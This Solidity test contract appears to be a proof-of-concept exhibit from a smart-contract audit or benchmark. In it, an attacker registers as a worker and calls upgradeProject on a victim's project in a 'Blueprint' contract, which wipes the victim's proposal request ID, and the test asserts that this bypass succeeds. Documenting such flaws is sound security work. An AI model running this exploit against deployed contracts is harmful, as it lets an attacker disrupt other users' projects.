// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_270_L11_r1 is ExhibitHarness {
    function _victimCreatesProject(address victim) private returns (bytes32 pid, bytes32 reqId) {
        vm.prank(victim);
        (pid, reqId) = blueprint.createProjectIDAndProposalRequest(
            bytes32(uint256(0xBEEF)), "base64RecParam", "https://server.example"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xA77AC);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim creates a project with an active proposal request.
        (bytes32 pid, bytes32 reqId) = _victimCreatesProject(victim);
        assertTrue(reqId != bytes32(0), "victim request not created");

        // Attacker registers as a worker (no special privilege over others' projects).
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(bytes("attacker-worker-key"));

        // Attacker resets the victim's project via upgradeProject.
        bytes memory data = abi.encodeWithSelector(BlueprintCore.upgradeProject.selector, pid);
        bool ok = _bypass("workerResetsForeignProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject did not succeed");

        // Verify the reset took effect: proposal request ID cleared.
        (, bytes32 proposalAfter,) = blueprint.getProjectInfo(pid);
        assertEq(proposalAfter, bytes32(0), "project proposal request was not reset");
    }
}
